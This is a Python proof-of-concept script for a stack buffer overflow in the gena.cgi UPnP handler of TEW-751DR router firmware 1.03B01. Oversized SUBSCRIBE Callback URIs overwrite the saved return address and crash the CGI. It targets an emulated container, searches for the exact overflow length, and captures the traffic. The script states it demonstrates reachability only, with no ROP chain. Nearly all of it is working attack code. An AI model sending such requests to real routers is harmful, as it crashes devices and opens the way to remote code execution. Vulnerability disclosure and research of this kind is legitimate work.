#!/usr/bin/env python3
"""Proof of concept: unbounded sprintf in GENA_notify_init -- TEW-751DR 1.03B01.

A SUBSCRIBE to gena.cgi formats the whole CGI environment into a 548-byte stack
buffer with sprintf and no length limit. The CALLBACK URI lands in that format
string as `URI=/%s`, so its length decides whether saved $ra survives.

This PoC does not try to control execution. It demonstrates the overflow exists
and is remotely reachable, by showing the same request is accepted one byte below
the boundary and kills the CGI one byte above it.

    ./poc_gena_overflow.py                 # discover the published port
    TARGET=http://127.0.0.1:49152 ./poc_gena_overflow.py

Boundary arithmetic, measured against this build:

    buffer at $sp+0x38, saved $ra at $sp+0x25c   -> 548 bytes of room
    formatted length = base + len(URI)
    base for service=OSInfo1, HOST=REMOTE=10.0.0.9, 3-digit pid = 158

so 389 bytes of URI fills the buffer exactly and 390 overwrites saved $ra.
"""
from __future__ import annotations

import http.client
import os
import re
import subprocess
import sys
import time

CONTAINER = os.environ.get("CONTAINER", "tew751dr")
CONTAINER_PORT = int(os.environ.get("CONTAINER_PORT", "49152"))
SERVER_ID = os.environ.get("SERVER_ID", "LAN-1")
CAPTURE = os.environ.get("PCAP", "captures/tew751dr-gena-notify-overflow.pcap")

PATH = "/gena.cgi?service=OSInfo1"
WINDOW = 0x25C - 0x38   # buffer -> saved $ra = 548
BASE = 158              # skeleton for service=OSInfo1, HOST=REMOTE=10.0.0.9, 3-digit pid

# total = BASE + len(URI) must stay <= WINDOW to leave saved $ra intact, so the
# largest safe URI is WINDOW - BASE - 1 and the smallest fatal one is WINDOW - BASE.
# BASE shifts by one when the pid gains a digit, which is why the control step
# below fails loudly instead of guessing.
SAFE_URI = WINDOW - BASE - 1      # 389
FIRST_OVERFLOW = WINDOW - BASE    # 390


def docker(*args: str) -> subprocess.CompletedProcess:
    return subprocess.run(args, capture_output=True, text=True, check=False)


def target_port() -> int:
    if target := os.environ.get("TARGET"):
        return int(target.rstrip("/").rsplit(":", 1)[1])
    out = docker("docker", "port", CONTAINER, f"{CONTAINER_PORT}/tcp").stdout.strip()
    if not out:
        raise SystemExit(f"port {CONTAINER_PORT}/tcp not published for {CONTAINER}")
    return int(out.splitlines()[0].rsplit(":", 1)[1])


def kill_count() -> int:
    """httpd logs `child process N killed by signal M` -- the crash oracle.

    Status codes are useless here: httpd answers 200 even when the CGI it ran is
    already dead, because the request itself was well formed. The signal log is
    the only unambiguous evidence, and it is the firmware's own record.
    """
    r = docker("docker", "exec", CONTAINER, "sh", "-c",
               "grep -c 'killed by signal' /firmware/var/tmp/error.log 2>/dev/null || echo 0")
    try:
        return int(r.stdout.strip() or 0)
    except ValueError:
        return 0


def subscribe(port: int, uri_len: int) -> str:
    """Send SUBSCRIBE with a CALLBACK path of `uri_len` filler bytes."""
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=15)
    conn.putrequest("SUBSCRIBE", PATH)
    conn.putheader("NT", "upnp:event")
    conn.putheader("Timeout", "Second-1800")
    conn.putheader("Callback", f"<http://10.0.0.9/{'A' * uri_len}>")
    conn.endheaders()
    try:
        resp = conn.getresponse()
        try:
            resp.read(80)
        except Exception:
            pass
        return str(resp.status)
    except Exception as exc:
        return type(exc).__name__
    finally:
        conn.close()


def probe(port: int, uri_len: int, settle: float = 1.0) -> tuple[str, int]:
    before = kill_count()
    status = subscribe(port, uri_len)
    time.sleep(settle)
    return status, kill_count() - before


def find_boundary(port: int, low: int = 300, high: int = 400) -> int | None:
    """Binary-search the largest URI that leaves saved $ra intact.

    The boundary depends on the pid width, which changes between runs, so the
    constant is a prediction and this is the measurement. Returns None if even
    the low end crashes, which means the model is wrong rather than merely off.
    """
    if probe(port, low, settle=1.2)[1]:
        return None
    while low + 1 < high:
        mid = (low + high) // 2
        _, kills = probe(port, mid, settle=1.2)
        if kills:
            high = mid
        else:
            low = mid
    return low


def capture_start(port: int) -> subprocess.Popen | None:
    """Capture the two requests on the host, so the image carries no tooling."""
    binary = "dumpcap" if os.popen("command -v dumpcap").read().strip() else None
    if binary is None:
        return None
    os.makedirs(os.path.dirname(CAPTURE) or ".", exist_ok=True)
    if os.path.exists(CAPTURE):
        os.remove(CAPTURE)
    iface = os.environ.get("CAPTURE_IFACE", "lo0")
    proc = subprocess.Popen([binary, "-i", iface, "-f", f"tcp port {port}",
                             "-w", os.path.abspath(CAPTURE), "-q"],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(2)
    return proc if proc.poll() is None else None


def capture_stop(proc: subprocess.Popen | None) -> bool:
    if proc is None:
        return False
    proc.send_signal(2)  # SIGINT; SIGTERM truncates the pcap at its 24-byte header
    try:
        proc.wait(timeout=10)
    except subprocess.TimeoutExpired:
        proc.kill()
        proc.wait(timeout=5)
    return os.path.exists(CAPTURE) and os.path.getsize(CAPTURE) > 24


def request_lines() -> list[str]:
    if not os.path.exists(CAPTURE):
        return []
    r = subprocess.run(["tshark", "-r", CAPTURE, "-Y", "tcp.len > 0",
                        "-T", "fields", "-e", "tcp.payload"],
                       capture_output=True, text=True, check=False)
    out = []
    for row in r.stdout.splitlines():
        row = row.strip()
        if not row:
            continue
        try:
            text = bytes.fromhex(row.replace(":", "")).decode("utf-8", "replace")
        except ValueError:
            continue
        for line in text.replace("\r", "").split("\n"):
            if line.startswith("SUBSCRIBE ") or line.lower().startswith("callback:"):
                out.append(line.strip()[:110])
    return out


def main() -> int:
    port = target_port()
    print(f"target: 127.0.0.1:{port}/gena.cgi?service=OSInfo1")
    print(f"buffer $sp+0x38 -> saved $ra $sp+0x25c = {WINDOW} bytes")
    print(f"base for this service/host = {BASE}; last fitting URI = {SAFE_URI}\n")

    capture = capture_start(port)
    try:
        print(f"[1/2] control: URI of {SAFE_URI} bytes "
              f"(formatted {BASE + SAFE_URI}, leaves saved $ra intact)")
        status, kills = probe(port, SAFE_URI, settle=1.5)
        print(f"      HTTP {status}, child killed by signal: {kills}")
        safe_len, fatal_len = SAFE_URI, FIRST_OVERFLOW
        if kills:
            print("      boundary is lower than predicted -- measuring it",
                  file=sys.stderr)
            measured = find_boundary(port)
            if measured is None:
                print("      could not find a safe length; aborting", file=sys.stderr)
                return 1
            safe_len, fatal_len = measured, measured + 1
            print(f"      measured boundary: {safe_len} fits, {fatal_len} overflows")

        print(f"\n[2/2] payload: URI of {fatal_len} bytes "
              f"(one byte past the measured boundary)")
        status, kills = probe(port, fatal_len, settle=1.5)
        print(f"      HTTP {status}, child killed by signal: {kills}")
        if not kills:
            print("\nNO CRASH at the boundary length.", file=sys.stderr)
            return 1
    finally:
        captured = capture_stop(capture)

    print("\n>>> STACK OVERFLOW CONFIRMED <<<")
    print("  saved $ra overwritten by CALLBACK-controlled bytes;")
    print("  the CGI died of SIGSEGV and httpd recorded it.")
    print(f"\n  window:  {WINDOW} bytes")
    print(f"  last fitting URI length: {safe_len}")
    print(f"  overflowing URI length:  {fatal_len}")

    if captured:
        print(f"\nwire evidence: {CAPTURE} ({os.path.getsize(CAPTURE)} bytes)")
        for line in request_lines():
            print(f"    {line}")
    else:
        print("\n(no pcap: dumpcap unavailable or BPF permission denied)")

    print("\nNote: this demonstrates reachability, not controlled execution.")
    print("      $ra is attacker-influenced but no ROP chain was built.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
